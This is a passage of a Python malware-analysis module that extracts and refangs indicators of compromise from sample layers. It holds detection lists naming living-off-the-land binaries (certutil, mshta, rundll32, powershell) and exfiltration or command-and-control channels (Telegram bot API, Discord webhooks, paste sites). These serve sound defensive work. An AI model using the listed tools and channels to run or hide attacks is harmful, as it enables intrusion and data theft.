# =============================================================================
# IOC  (indicator extraction from every layer; values stored refanged)
# =============================================================================
#
# Extracted URLs/domains/IPs are IOCs only: they are NEVER fetched or resolved.

import itertools

#: TLDs accepted for bare domains (ccTLDs + common/abused gTLDs).  TLDs that clash
#: with code members or file extensions (".name", ".run", ".py", ".sh", ".ps",
#: ".zip", ".mov", ...) are only accepted when the domain is the host of a URL.
_IOC_CC_TLDS = set("""
ac ad ae af ag ai al am ao aq ar as at au aw ax az ba bb bd be bf bg bh bi bj bm bn bo br bs bt
bw by bz ca cc cd cf cg ch ci ck cl cm cn co cr cu cv cw cx cy cz de dj dk dm do dz ec ee eg er
es et eu fi fj fk fm fo fr ga gd ge gf gg gh gi gl gm gn gp gq gr gs gt gu gw gy hk hm hn hr ht
hu id ie il im in io iq ir is it je jm jo jp ke kg kh ki km kn kp kr kw ky kz la lb lc li lk lr
ls lt lu lv ly ma mc me mg mh mk ml mm mn mo mp mq mr mt mu mv mw mx my mz na nc ne nf ng ni nl
no np nr nu nz om pa pe pf pg ph pk pn pr pt pw qa re ro rs ru rw sa sb sc sd se sg si sk sl sm
sn sr ss st su sv sx sy sz tc td tf tg th tj tk tl tm tn to tr tt tv tw tz ua ug uk us uy uz va
vc ve vg vi vn vu wf ws ye yt za zm zw
""".split())
_IOC_GTLDS = set("""
com net org edu gov mil int info biz pro mobi asia tel xxx onion test example invalid localhost
app dev xyz top club online site website space store shop tech live icu fun cloud host press
link click work world today email digital life news buzz rest cyou monster bond sbs cfd beauty
lol quest support services solutions agency company center network systems group global
media social blog page wiki tokyo london berlin moscow vip win bid loan date review trade
party science stream download racing accountant cricket faith men gdn kim ltd mom pw rocks
studio guru ninja best bar casa sale fit uno ink red blue pink black design art
""".split())
#: TLDs that collide with code members / English words: bare matches need >= 3 labels
_IOC_CODE_TLDS = {"name", "run", "download", "link", "date", "page", "media", "host", "press",
                  "space", "site", "stream", "review", "trade", "party", "win", "bid", "loan",
                  "faith", "men", "red", "blue", "pink", "black", "design", "art", "fit", "sale",
                  "best", "bar", "fun", "app", "dev", "live", "life", "world", "today", "email",
                  "digital", "news", "work", "rest", "group", "center", "network", "systems",
                  "support", "services", "solutions", "company", "global", "social", "blog", "wiki",
                  "cloud", "tech", "online", "website", "store", "shop", "studio", "ink", "science",
                  "guru", "ninja", "rocks", "quest", "lol", "click", "in", "is", "it", "to", "at",
                  "be", "me", "my", "no", "as", "am", "id", "do", "so", "ps", "ms", "tv", "us",
                  "go", "re", "vc", "ws", "localhost", "invalid", "example"}
_IOC_ALL_TLDS = _IOC_CC_TLDS | _IOC_GTLDS
#: file extensions that must never be read as a TLD for bare (non-URL) matches
_IOC_FILE_EXTS = {"exe", "dll", "sys", "scr", "cpl", "ocx", "ps1", "psm1", "psd1", "vbs", "vbe",
                  "js", "jse", "wsf", "wsh", "hta", "bat", "cmd", "lnk", "msi", "msp", "jar",
                  "doc", "docx", "docm", "dot", "dotm", "xls", "xlsx", "xlsm", "xlsb", "xlam",
                  "ppt", "pptx", "pptm", "rtf", "pdf", "one", "iso", "img", "vhd", "zip", "rar",
                  "7z", "gz", "tar", "cab", "txt", "log", "ini", "cfg", "dat", "tmp", "bin", "xml",
                  "json", "html", "htm", "php", "asp", "aspx", "jsp", "png", "jpg", "jpeg", "gif",
                  "bmp", "ico", "svg", "py", "pl", "sh", "rb", "cs", "vb", "md", "csv", "eml",
                  "msg", "url", "reg", "inf", "chm", "pif", "mov", "mp4", "mp3", "wav"}
#: second-level labels that are .NET / COM namespaces, not hosts
_IOC_CODE_PREFIXES = ("system.", "microsoft.", "wscript.", "scripting.", "adodb.", "msxml2.",
                      "winhttp.", "shell.", "excel.", "word.", "outlook.", "powerpoint.",
                      "window.", "document.", "this.", "self.", "math.", "string.", "array.",
                      "object.", "json.", "console.", "navigator.", "location.", "activexobject.",
                      "wmi.", "winmgmts.", "vbscript.", "jscript.")

LOLBINS = ("certutil", "mshta", "regsvr32", "rundll32", "bitsadmin", "wmic", "msiexec", "cmstp",
           "installutil", "regasm", "regsvcs", "msbuild", "forfiles", "schtasks", "wscript",
           "cscript", "powershell", "pwsh", "odbcconf", "mavinject", "esentutl", "extrac32",
           "certreq", "ieexec", "msxsl", "pcalua", "syncappvpublishingserver", "presentationhost",
           "infdefaultinstall", "cmdkey", "netsh", "vssadmin", "bcdedit", "wevtutil", "diskshadow",
           "scriptrunner", "xwizard", "dnscmd", "msdt", "control", "hh", "curl", "expand",
           "findstr", "reg", "sc", "net", "attrib", "icacls", "ftp", "bash", "wsl", "replace",
           "makecab", "tar", "explorer", "conhost", "cmd", "mmc", "verclsid", "workfolders",
           "appinstaller", "desktopimgdownldr", "ngen", "csc", "jsc", "vbc", "dfsvc", "eventvwr",
           "fodhelper", "sdclt", "computerdefaults", "wuauclt", "ie4uinit", "register-cimprovider")
#: names that are too generic to report without ".exe" or a switch right after them
_IOC_WEAK_LOLBINS = {"control", "hh", "curl", "expand", "findstr", "reg", "sc", "net", "attrib",
                     "icacls", "ftp", "bash", "wsl", "replace", "tar", "explorer", "conhost", "cmd",
                     "mmc", "csc", "jsc", "vbc", "ngen", "msdt", "eventvwr", "sdclt", "makecab"}

#: sub-commands that make a generic name a command line (``net user``, ``reg add``)
_IOC_LOLBIN_SUBCMDS = {
    "net": ("user", "localgroup", "group", "use", "share", "stop", "start", "view", "accounts",
            "session", "config"),
    "reg": ("add", "query", "delete", "save", "export", "import", "copy", "load"),
    "sc": ("create", "config", "start", "stop", "delete", "query", "qc", "failure"),
    "curl": ("http", "https", "hxxp"), "tar": ("xf", "cf"), "expand": (),
    "explorer": (), "cmd": (), "msdt": (),
}

_IOC_RX = {
    "url": re.compile(r"(?i)\b(?:https?|hxxps?|h\[?tt\]?ps?|ftps?|fxp|sftp|wss?|smb)\[?:\]?//"
                      r"[^\s'\"<>`\\^{}|]{2,2000}"),
    "host_ip_port": re.compile(r"(?<![\d.])((?:\d{1,3}\.){3}\d{1,3})(?::(\d{2,5}))?(?![\d.]|\w)"),
    "domain": re.compile(r"(?i)(?<![\w@$%.\-/\\])((?:[a-z0-9](?:[a-z0-9\-]{0,61}[a-z0-9])?\.)+"
                         r"([a-z][a-z0-9\-]{0,22}[a-z0-9]|[a-z]{2}))(?![\w\-(]|\.[a-z0-9])"),
    "ipv6": re.compile(r"(?i)(?<![\w:.])((?:[0-9a-f]{1,4}:){1,7}:?(?::?[0-9a-f]{1,4}){1,7}|::(?:[0-9a-f]{1,4}:){0,5}[0-9a-f]{1,4})(?![\w:.])"),
    "email": re.compile(r"(?i)(?<![\w.+-])([a-z0-9][a-z0-9._%+\-]{0,63}@(?:[a-z0-9](?:[a-z0-9\-]{0,61}[a-z0-9])?\.)+[a-z]{2,24})\b"),
    "path": re.compile(r"(?i)(?<![\w\\])((?:[a-z]:|%[a-z_]{2,30}%|\$env:[a-z_]{2,30}|\\\\[a-z0-9_.\-$]{1,64}\\[a-z0-9_.\-$ ]{1,80})"
                       r"(?:\\[^\\/:*?\"<>|\r\n\t'`;,()=%$]{1,120}(?=\\)){0,20}"
                       r"\\[^\\/:*?\"<>|\r\n\t'`;,()=%$\s]{1,120})"),
    "registry": re.compile(r"(?i)\b(HKEY_LOCAL_MACHINE|HKEY_CURRENT_USER|HKEY_CLASSES_ROOT|HKEY_USERS|"
                           r"HKEY_CURRENT_CONFIG|HKLM|HKCU|HKCR|HKU|HKCC)(?::\\?|\\)"
                           r"([^\r\n\t'\"`<>|;,]{2,300})"),
    "mutex": re.compile(r"(?i)(?:CreateMutex(?:Ex)?[AW]?|OpenMutex[AW]?)\s*\([^)\r\n]{0,120}?[\"']([^\"'\r\n]{3,120})[\"']"
                        r"|Threading\.Mutex\]?(?:::new)?\s*\(\s*[^,)\r\n]{0,40},\s*[\"']([^\"'\r\n]{3,120})[\"']"
                        r"|New-Object\s+(?:-TypeName\s+)?(?:System\.)?Threading\.Mutex\s*(?:-ArgumentList\s*)?\(?\s*[^,)\r\n]{0,40},\s*[\"']([^\"'\r\n]{3,120})[\"']"
                        r"|[\"']((?:Global|Local)\\[^\"'\\\r\n]{3,120})[\"']"),
    "task": re.compile(r"(?i)\bschtasks(?:\.exe)?\b[^\r\n]{0,300}?/tn\s+(?:\"([^\"\r\n]{1,200})\"|'([^'\r\n]{1,200})'|([^\s\"'/][^\s]{0,199}))"
                       r"|\b(?:Register|New|Set)-ScheduledTask\b[^\r\n]{0,300}?-TaskName\s+(?:\"([^\"\r\n]{1,200})\"|'([^'\r\n]{1,200})'|([^\s\"'-][^\s]{0,199}))"),
    "ua_mozilla": re.compile(r"Mozilla/\d\.\d \([^)\r\n]{3,200}\)[^\"'\r\n`]{0,200}"),
    "ua_header": re.compile(r"(?i)User-?Agent[\"']?\s*(?:[:=,]|\s-Value)\s*[\"']([^\"'\r\n]{4,300})[\"']"
                            r"|-UserAgent\s+[\"']([^\"'\r\n]{4,300})[\"']"),
    "btc_bech32": re.compile(r"\b(bc1[ac-hj-np-z02-9]{11,71})\b"),
    "btc_base58": re.compile(r"(?<![A-Za-z0-9])([13][a-km-zA-HJ-NP-Z1-9]{25,34})(?![A-Za-z0-9])"),
    "eth": re.compile(r"(?<![A-Za-z0-9])(0x[a-fA-F0-9]{40})(?![A-Za-z0-9])"),
    "xmr": re.compile(r"(?<![A-Za-z0-9])(4[0-9AB][1-9A-HJ-NP-Za-km-z]{93})(?![A-Za-z0-9])"),
    "attack": re.compile(r"\b(T1\d{3}(?:\.\d{3})?)\b"),
    "lolbin": re.compile(r"(?i)(?<![\w\-.$])(" + "|".join(sorted((re.escape(x) for x in LOLBINS),
                                                                  key=len, reverse=True))
                         + r")(\.exe)?(?![\w\-])(?:\s+([/\-]?\w+))?"),
    "filename": re.compile(r"(?i)(?<![\w\-.%$])([\w\-]{1,80}\.(?:exe|dll|scr|cpl|ocx|ps1|psm1|vbs|vbe|jse|js|wsf|hta|"
                           r"bat|cmd|lnk|msi|jar|iso|img|vhd|one|docm|xlsm|dotm|xlam|pptm|sys))(?![\w\-])"),
}

_IOC_C2_PATTERNS = (
    (re.compile(r"(?i)api\.telegram\.org/bot\d{5,}:[\w\-]{20,}"), "Telegram bot API"),
    (re.compile(r"(?i)(?:^|//)(?:t\.me|telegram\.me)/[\w+]{3,}"), "Telegram channel"),
    (re.compile(r"(?i)discord(?:app)?\.com/api/webhooks/\d+/[\w\-]+"), "Discord webhook"),
    (re.compile(r"(?i)(?:cdn|media)\.discordapp\.(?:com|net)/attachments/"), "Discord CDN"),
    (re.compile(r"(?i)pastebin\.com/(?:raw/)?\w{4,}"), "Pastebin"),
    (re.compile(r"(?i)gist\.github(?:usercontent)?\.com/"), "GitHub Gist"),
    (re.compile(r"(?i)raw\.githubusercontent\.com/"), "GitHub raw"),
    (re.compile(r"(?i)(?:paste\.ee|hastebin\.com|ghostbin\.\w+|rentry\.(?:co|org)|controlc\.com|"
                r"paste\.c-net\.org|pastes\.io|justpaste\.it|textbin\.net|dpaste\.\w+)/"), "Paste site"),
)

_B58 = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz"


def _ioc_b58check(s: str) -> bool:
    n = 0
    for ch in s:
        i = _B58.find(ch)
        if i < 0:
            return False
        n = n * 58 + i
    raw = n.to_bytes((n.bit_length() + 7) // 8, "big")
    raw = b"\x00" * (len(s) - len(s.lstrip("1"))) + raw
    if len(raw) != 25:
        return False
    return hashlib.sha256(hashlib.sha256(raw[:-4]).digest()).digest()[:4] == raw[-4:]


def _ioc_bech32(s: str) -> bool:
    charset = "qpzry9x8gf2tvdw0s3jn54khce6mua7l"
    s = s.lower()
    hrp, _, data = s.rpartition("1")
    if hrp != "bc" or len(data) < 6:
        return False
    vals = [charset.find(c) for c in data]
    if min(vals) < 0:
        return False
    gen = (0x3B6A57B2, 0x26508E6D, 0x1EA119FA, 0x3D4233DD, 0x2A1462B3)
    chk = 1
    for v in [ord(x) >> 5 for x in hrp] + [0] + [ord(x) & 31 for x in hrp] + vals:
        b = chk >> 25
        chk = ((chk & 0x1FFFFFF) << 5) ^ v
        for i in range(5):
            chk ^= gen[i] if (b >> i) & 1 else 0
    return chk in (1, 0x2BC830A3)            # bech32 / bech32m


def _ioc_refang_text(text: str) -> str:
    """Undo common defanging so defanged reports/samples still yield IOCs."""
    t = re.sub(r"(?i)\bh(?:xx|\[xx\]|\[tt\]|tt)p(s?)\[?:\]?//", r"http\1://", text)
    t = re.sub(r"(?i)\bfxp(s?)://", r"ftp\1://", t)
    t = re.sub(r"\[\.\]|\(\.\)|\{\.\}|\[dot\]|\(dot\)|\s\[dot\]\s", ".", t)
    t = t.replace("[:]", ":").replace("[://]", "://").replace("[@]", "@").replace("[at]", "@")
    return t


def _ioc_ctx(text: str, start: int, end: int) -> str:
    return text[max(0, start - 40): end + 40].replace("\r", " ").replace("\n", " ")[:200]


def _ioc_clean_url(u: str) -> str:
    u = u.rstrip(".,;:!?'\")]}>")
    # balance a trailing ')' only when the URL has an opening '('
    while u.endswith(")") and u.count("(") < u.count(")"):
        u = u[:-1]
    u = re.sub(r"(?i)^h(?:xx|tt)p", "http", u)
    u = re.sub(r"(?i)^fxp", "ftp", u)
    m = re.match(r"(?i)^([a-z][a-z0-9+.\-]*)://", u)
    if m:                                    # scheme is case-insensitive: hTtPs:// == https://
        u = m.group(1).lower() + u[m.end(1):]
    for cut in ("'+'", '"+"', "'&'", '"&"', "&quot;", "%27", "'", '"'):
        idx = u.find(cut)
        if idx > 8:
            u = u[:idx]
    return u


#: XML / schema namespace hosts: identifiers inside markup (XAML, OOXML, SVG), never contacted
_IOC_NAMESPACE_HOSTS = {"schemas.microsoft.com", "schemas.openxmlformats.org", "www.w3.org", "w3.org",
                        "purl.org", "ns.adobe.com", "schemas.xmlsoap.org", "schemas.android.com"}


def _ioc_namespace_url(url: str, host: str) -> bool:
    """True for XML namespace / schema identifiers such as the XAML presentation namespace."""
    if host not in _IOC_NAMESPACE_HOSTS:
        return False
    return "?" not in url and not re.search(r"(?i)\.(?:exe|dll|ps1|vbs|js|hta|zip|msi|bat|cmd|txt|bin)$", url)


_IOC_CONCAT_RX = re.compile(r"(\"[^\"\r\n]{0,400}\"|'[^'\r\n]{0,400}')(?:\s*[+&]\s*(\"[^\"\r\n]{0,400}\"|'[^'\r\n]{0,400}'))+")


def ioc_join_concat(text: str) -> str:
    """Join adjacent string-literal concatenations (``"htt" + "ps://a" & "b.test"``) so URLs that
    a decoder left as concatenation fragments become plain text.  Returns ``text`` unchanged
    when nothing is joined."""
    if "+" not in text and "&" not in text:
        return text

    def join(m: re.Match) -> str:
        parts = re.findall(r"\"([^\"\r\n]*)\"|'([^'\r\n]*)'", m.group(0))
        return '"' + "".join(a or b for a, b in parts) + '"'
    return _IOC_CONCAT_RX.sub(join, text[: LIMITS["max_regex_input"]])


def _ioc_host_of(url: str) -> str:
    m = re.match(r"(?i)^[a-z][a-z0-9+.\-]*://(?:[^@/]*@)?(\[[^\]]+\]|[^:/?#]+)", url)
    return m.group(1).strip("[]").lower() if m else ""


def _ioc_valid_ipv4(s: str) -> bool:
    try:
        ip = ipaddress.IPv4Address(s)
    except ValueError:
        return False
    return not (ip.is_loopback or ip.is_unspecified or ip.is_multicast or ip.is_link_local
                or s == "255.255.255.255" or s.startswith("0."))


def _ioc_valid_domain(d: str, from_url: bool = False) -> bool:
    """TLD sanity; bare (non-URL) matches also reject file extensions and code members."""
    d = d.lower().rstrip(".")
    labels = d.split(".")
    if len(labels) < 2 or len(d) > 253 or any(not lbl for lbl in labels):
        return False
    tld = labels[-1]
    if tld not in _IOC_ALL_TLDS:
        return False
    if from_url:
        return True
    if tld in _IOC_FILE_EXTS:
        return False
    if tld in _IOC_CODE_TLDS and len(labels) < 3:
        return False
    if any(d.startswith(p) for p in _IOC_CODE_PREFIXES):
        return False
    if all(lbl.isdigit() for lbl in labels[:-1]):
        return False
    return len(labels[-2]) >= 2 or len(labels) > 2


def _ioc_domain_case_ok(raw: str) -> bool:
    """Reject CamelCase member access such as ``System.Net`` or ``Shell.Application``."""
    labels = raw.split(".")
    for i, lbl in enumerate(labels):
        core = lbl.replace("-", "")
        if not core or core.islower() or core.isupper() or core.isdigit():
            continue
        if i < len(labels) - 1 and lbl[0].isupper() and lbl[1:].replace("-", "").islower():
            continue                                   # "Google.com" style
        return False
    return True


def _ioc_scan(text: str) -> Iterator[tuple[str, str, str]]:
    """Yield ``(type, value, context)`` from text (values refanged)."""
    raw = text[: LIMITS["max_regex_input"]]
    t = _ioc_refang_text(raw)
    url_hosts: set[str] = set()
    url_spans: list[tuple[int, int]] = []
    for m in _IOC_RX["url"].finditer(t):
        u = _ioc_clean_url(m.group(0))
        host = _ioc_host_of(u)
        if not host or len(u) < 10:
            continue
        # a host without a dot is a string-building leftover ("https://" + "off..."), not an
        # indicator - except localhost / IP literals
        if not (_ioc_valid_ipv4(host) or ":" in host or _ioc_valid_domain(host, from_url=True)
                or host == "localhost"):
            continue
        if _ioc_namespace_url(u, host):
            continue
        url_spans.append((m.start(), m.start() + len(u)))
        c = _ioc_ctx(t, m.start(), m.end())
        yield "url", u, c
        url_hosts.add(host)
        if re.fullmatch(r"[\d.]+", host):
            if _ioc_valid_ipv4(host):
                yield "ip", host, c
        elif ":" in host:
            with contextlib.suppress(ValueError):
                yield "ip", str(ipaddress.IPv6Address(host)), c
        elif "." in host:
            yield "domain", host, c
        for rx, _label in _IOC_C2_PATTERNS:
            if rx.search(u):
                yield "c2_channel", u, c
                break

    def in_url(pos: int) -> bool:
        return any(a <= pos < b for a, b in url_spans)

    for m in _IOC_RX["email"].finditer(t):
        e = m.group(1)
        dom = e.rsplit("@", 1)[1].lower()
        if _ioc_valid_domain(dom, from_url=True) and not in_url(m.start()):
            yield "email", e.lower(), _ioc_ctx(t, m.start(), m.end())
    email_spans = [(m.start(), m.end()) for m in _IOC_RX["email"].finditer(t)]
    for m in _IOC_RX["domain"].finditer(t):
        dom = m.group(1)
        if in_url(m.start()) or any(a <= m.start() < b for a, b in email_spans):
            continue
        if dom.lower() in url_hosts:
            continue
        before = t[max(0, m.start() - 1): m.start()]
        if before in ("$", "[", ".", "@"):
            continue
        if not _ioc_domain_case_ok(dom) or not _ioc_valid_domain(dom):
            continue
        yield "domain", dom.lower(), _ioc_ctx(t, m.start(), m.end())
    for m in _IOC_RX["host_ip_port"].finditer(t):
        ip = m.group(1)
        pre = t[max(0, m.start() - 9): m.start()].lower()
        if "version" in pre or pre.endswith(("v", "ver ", "ver.")):
            continue
        if _ioc_valid_ipv4(ip) and not in_url(m.start()):
            yield "ip", ip, _ioc_ctx(t, m.start(), m.end())
    for m in _IOC_RX["ipv6"].finditer(t):
        cand = m.group(1)
        if cand.count(":") < 2 or len(cand) < 6 or in_url(m.start()):
            continue
        groups = [g for g in cand.split(":") if g]
        if len(groups) < 3 and "::" not in cand:
            continue
        if not any(ch.isdigit() for ch in cand):
            continue
        try:
            ip6 = ipaddress.IPv6Address(cand)
        except ValueError:
            continue
        if ip6.is_loopback or ip6.is_unspecified or ip6.is_multicast:
            continue
        yield "ip", str(ip6), _ioc_ctx(t, m.start(), m.end())
    for m in _IOC_RX["path"].finditer(t):
        p = m.group(1).rstrip(" .")
        if len(p) < 5 or p.count("\\") < 1:
            continue
        if re.fullmatch(r"(?i)[a-z]:\\", p):
            continue
        yield "path", p, _ioc_ctx(t, m.start(), m.end())
    for m in _IOC_RX["registry"].finditer(t):
        hive = m.group(1).upper()
        hive = {"HKEY_LOCAL_MACHINE": "HKLM", "HKEY_CURRENT_USER": "HKCU", "HKEY_CLASSES_ROOT": "HKCR",
                "HKEY_USERS": "HKU", "HKEY_CURRENT_CONFIG": "HKCC"}.get(hive, hive)
        rest = m.group(2).strip().rstrip("\\ .)")
        rest = re.split(r"\s+/[vdtf]\b|\s+-(?:Name|Value|PropertyType|Force)\b", rest)[0].strip()
        if len(rest) >= 3:
            yield "registry", f"{hive}\\{rest}", _ioc_ctx(t, m.start(), m.end())
    for m in _IOC_RX["mutex"].finditer(t):
        name = next((g for g in m.groups() if g), None)
        if name:
            yield "mutex", name, _ioc_ctx(t, m.start(), m.end())
    for m in _IOC_RX["task"].finditer(t):
        name = next((g for g in m.groups() if g), None)
        if name:
            yield "task", name.strip(), _ioc_ctx(t, m.start(), m.end())
    for m in _IOC_RX["ua_mozilla"].finditer(t):
        yield "user_agent", m.group(0).strip(), _ioc_ctx(t, m.start(), m.end())
    for m in _IOC_RX["ua_header"].finditer(t):
        ua = next((g for g in m.groups() if g), None)
        if ua and not ua.startswith("Mozilla/"):
            yield "user_agent", ua.strip(), _ioc_ctx(t, m.start(), m.end())
    for m in _IOC_RX["btc_bech32"].finditer(t):
        if _ioc_bech32(m.group(1)):
            yield "wallet", m.group(1), "BTC (bech32)"
    for m in _IOC_RX["btc_base58"].finditer(t):
        if _ioc_b58check(m.group(1)):
            yield "wallet", m.group(1), "BTC (base58)"
    for m in _IOC_RX["eth"].finditer(t):
        v = m.group(1)
        if len(set(v[2:].lower())) > 6:
            yield "wallet", v, "ETH"
    for m in _IOC_RX["xmr"].finditer(t):
        yield "wallet", m.group(1), "XMR"
    for m in _IOC_RX["attack"].finditer(t):
        yield "attack", m.group(1), _ioc_ctx(t, m.start(), m.end())
    for m in _IOC_RX["lolbin"].finditer(t):
        name, exe, arg = m.group(1).lower(), m.group(2), (m.group(3) or "").lower()
        if name in _IOC_WEAK_LOLBINS and not (exe or arg[:1] in ("/", "-")
                                              or arg in _IOC_LOLBIN_SUBCMDS.get(name, ())):
            continue
        if in_url(m.start()):
            continue
        yield "lolbin", name, _ioc_ctx(t, m.start(), m.end())
    for m in _IOC_RX["filename"].finditer(t):
        if in_url(m.start()):
            continue
        yield "filename", m.group(1), _ioc_ctx(t, m.start(), m.end())


@provide("extract_iocs_text")
def extract_iocs_text(text: str, source: str = "") -> list[dict]:
    """Extract deduplicated IOCs from ``text``: [{type, value, defanged, source, context}].

    Accepts defanged input (``hxxp``, ``[.]``); values are returned refanged.
    """
    out: dict[tuple[str, str], dict] = {}
    text = text or ""
    joined = ioc_join_concat(text)
    scans: Iterable[tuple[str, str, str]] = _ioc_scan(text)
    if joined != text:
        scans = itertools.chain(scans, ((t, v, c) for t, v, c in _ioc_scan(joined)
                                        if t in ("url", "domain", "ip", "c2_channel", "email")))
    for typ, val, c in scans:
        val = val.strip().strip("'\"`<>()[]{},;")
        if not val:
            continue
        key = (typ, val.lower() if typ in ("domain", "email", "ip", "lolbin", "hash") else val)
        if key not in out:
            out[key] = {"type": typ, "value": val, "defanged": defang(val, typ), "source": source,
                        "context": c}
    return list(out.values())


def _ioc_strings(data: bytes, min_len: int = 6) -> str:
    """ASCII + UTF-16LE strings of a binary blob (bounded)."""
    blob = data[: 16 * 1024 * 1024]
    a = re.findall(rb"[\x20-\x7e]{%d,}" % min_len, blob)
    w = re.findall(rb"(?:[\x20-\x7e]\x00){%d,}" % min_len, blob)
    parts = [x.decode("ascii", "replace") for x in a[:200000]]
    parts += [x.decode("utf-16-le", "replace") for x in w[:200000]]
    return "\n".join(parts)


_IOC_SKIP_KINDS = {"image", "zip", "7z", "rar", "gzip", "iso", "ooxml", "onenote", "ole", "msg"}
_IOC_STRINGS_KINDS = {"pe", "dotnet", "elf", "shellcode", "binary", "unknown", "lnk"}


# --- provenance / verification ------------------------------------------------------
# Patsakis et al. ("Assessing LLMs in Malicious Code Deobfuscation of Real-world Malware
# Campaigns", arXiv 2404.19715) show LLM-recovered IOCs include near-miss hallucinations,
# so an IOC from an AI-proposed layer counts as verified only when OUR engine re-runs the
# recipe and reproduces the layer byte for byte.  Unverified IOCs are shown but never feed
# the verdict or YARA.

def _ioc_is_ai_layer(layer: Layer) -> bool:
    return layer.engine.startswith("ai:") or layer.engine == "ai-recipe" or "ai_expected" in layer.meta


@provide("layer_verified_local")
def layer_verified_local(ctx: AnalysisContext, layer: Layer) -> bool:
    """True when ``layer`` and all its ancestors were produced (or reproduced) locally."""
    cached = layer.meta.get("verified_local")
    if isinstance(cached, bool):
        return cached
    ok = True
    if layer.parent is not None and 0 <= layer.parent < len(ctx.layers):
        parent = ctx.layers[layer.parent]
        ok = layer_verified_local(ctx, parent)
        if ok and _ioc_is_ai_layer(layer):
            ok = False
            get, run = service("recipe_get"), service("recipe_run")
            if get and run and layer.recipe_id:
                try:
                    recipe = get(layer.recipe_id)
                    ok = bool(recipe) and run(recipe, parent.data) == layer.data
                except Exception:  # noqa: BLE001 - failure to reproduce means unverified
                    ok = False
            layer.meta["verification"] = ("reproduced by the local engine" if ok
                                          else "AI-proposed output not reproduced locally")
    layer.meta["verified_local"] = ok
    return ok


def _ioc_record(ctx: AnalysisContext, layer: Layer, typ: str, value: str, verified: bool) -> None:
    prov = ctx.document.setdefault("ioc_provenance", [])
    norm = value.lower() if typ in ("domain", "email", "hash", "ip", "lolbin") else value
    key = (typ, norm, layer.id)
    for e in prov:
        if (e["type"], e["norm"], e["layer_id"]) == key:
            return
    prov.append({"type": typ, "value": value, "norm": norm, "layer_id": layer.id, "engine": layer.engine,
                 "source": layer.label(), "verified_local": verified})


def _ioc_prov_entries(obj: Any) -> list[dict]:
    doc = obj.document if isinstance(obj, AnalysisContext) else (obj or {}).get("document") or {}
    return list(doc.get("ioc_provenance") or [])


@provide("ioc_is_verified")
def ioc_is_verified(ctx_or_report: Any, ioc_type: str, value: str) -> bool:
    """True unless every recorded origin of the IOC is an unverified AI-proposed layer.

    IOCs added by other parts (documents, QR, ...) without provenance count as local.
    """
    v = refang((value or "").strip())
    norm = v.lower() if ioc_type in ("domain", "email", "hash", "ip", "lolbin") else v
    entries = [e for e in _ioc_prov_entries(ctx_or_report) if e["type"] == ioc_type and e["norm"] == norm]
    return not entries or any(e.get("verified_local") for e in entries)


@provide("verified_iocs")
def verified_iocs(ctx_or_report: Any) -> list[dict]:
    """IOC dicts (report shape) whose origin is verified locally (safe for verdict/YARA)."""
    if isinstance(ctx_or_report, AnalysisContext):
        items = [i.to_dict() for i in ctx_or_report.iocs.values()]
    else:
        items = list((ctx_or_report or {}).get("iocs") or [])
    return [i for i in items if ioc_is_verified(ctx_or_report, i.get("type", ""), i.get("value", ""))]


_IOC_RUNS = re.compile(r"([^\w\r\n])\1{255,}")
#: certificate-authority / CRL / OCSP / timestamp / public DNS-over-HTTPS infrastructure that
#: every signed PE or TLS library carries as strings
_IOC_INFRA_SUFFIXES = ("entrust.net", "sectigo.com", "digicert.com", "globalsign.com", "globalsign.net",
                       "verisign.com", "symcb.com", "symcd.com", "thawte.com", "geotrust.com", "usertrust.com",
                       "comodoca.com", "comodo.com", "letsencrypt.org", "lencr.org", "icpbrasil.gov.br",
                       "quad9.net", "cloudflare-dns.com", "opendns.com", "dns.google", "postsignum.cz",
                       "postsignum.eu", "certigna.fr", "dhimyotis.com", "securetrust.com", "xrampsecurity.com",
                       "swisssign.com", "swisssign.net", "certicamara.com", "catcert.net", "accv.es", "fnmt.es",
                       "d-trust.net", "quovadisglobal.com", "oati.net", "oaticerts.com", "firmaprofesional.com",
                       "camerfirma.com", "ancert.com", "acabogacia.org", "echoworx.com", "ncdc.gov.sa",
                       "defence.gov.au", "appliedprivacy.net", "godaddy.com", "starfieldtech.com",
                       "amazontrust.com", "pki.goog", "identrust.com", "buypass.com", "trustwave.com",
                       "certum.pl", "ssl.com", "actalis.it", "harica.gr", "e-szigno.hu", "microsoft.com",
                       "windowsupdate.com", "openssl.org", "apache.org")
_IOC_INFRA_IPS = {"1.1.1.1", "1.0.0.1", "8.8.8.8", "8.8.4.4", "9.9.9.9", "149.112.112.112",
                  "208.67.222.222", "208.67.220.220", "2001:4860:4860::8888", "2001:4860:4860::8844",
                  "2606:4700:4700::1111", "2606:4700:4700::1001", "2620:fe::fe", "2620:fe::9",
                  "2620:119:35::35", "2620:119:53::53"}


def _ioc_infra_noise(typ: str, value: str) -> bool:
    """True for CA / CRL / OCSP / DoH infrastructure strings inside binaries."""
    v = value.lower()
    if typ == "ip":
        return v in _IOC_INFRA_IPS
    if typ not in ("url", "domain"):
        return False
    host = _ioc_host_of(v) if typ == "url" else v
    if re.match(r"(?:crl\d?|ocsp|crt|cacerts?|aia|pki|timestamp)\.", host):
        return True
    return any(host == d or host.endswith("." + d) for d in _IOC_INFRA_SUFFIXES)


def _ioc_compact(text: str) -> str:
    """Large padded layers: collapse long runs of one punctuation char and drop duplicate /
    punctuation-only lines before scanning (IOCs appear once anyway)."""
    t = _IOC_RUNS.sub(lambda m: m.group(1) * 8, text[: 4 * LIMITS["max_regex_input"]])
    seen: dict[str, None] = {}
    for line in t.splitlines():
        s = line.strip()
        if not s or s in seen or re.fullmatch(r"[\W_]{0,400}", s):
            continue
        if len(s) > 65536 and "://" not in s and "\\" not in s:
            s = s[:4096] + " " + s[-4096:]  # huge literal without URL/path markers: keep the edges
        seen[s] = None
    return "\n".join(seen)


@ioc_extractor("text-iocs", priority=50)
def _ioc_layer_extractor(ctx: AnalysisContext, layer: Layer) -> None:
    """Extract IOCs from every textual layer (and strings of binary layers), with provenance."""
    if layer.kind in _IOC_SKIP_KINDS:
        return
    binary = layer.kind in _IOC_STRINGS_KINDS
    if binary:
        text = _ioc_strings(layer.data)
        allowed = {"url", "domain", "ip", "email", "registry", "mutex", "user_agent", "wallet",
                   "c2_channel", "path", "task"}
    else:
        text = layer.text
        allowed = set(IOC_TYPES)
    if len(text) > (1 << 20):
        text = _ioc_compact(text)
    verified = layer_verified_local(ctx, layer)
    source = layer.label() + ("" if verified else " (AI-proposed, unverified)")
    for ioc in extract_iocs_text(text, source):
        if binary and _ioc_infra_noise(ioc["type"], ioc["value"]):
            continue                       # PKI / CRL / OCSP / public-DNS strings of a PE
        if ioc["type"] in allowed:
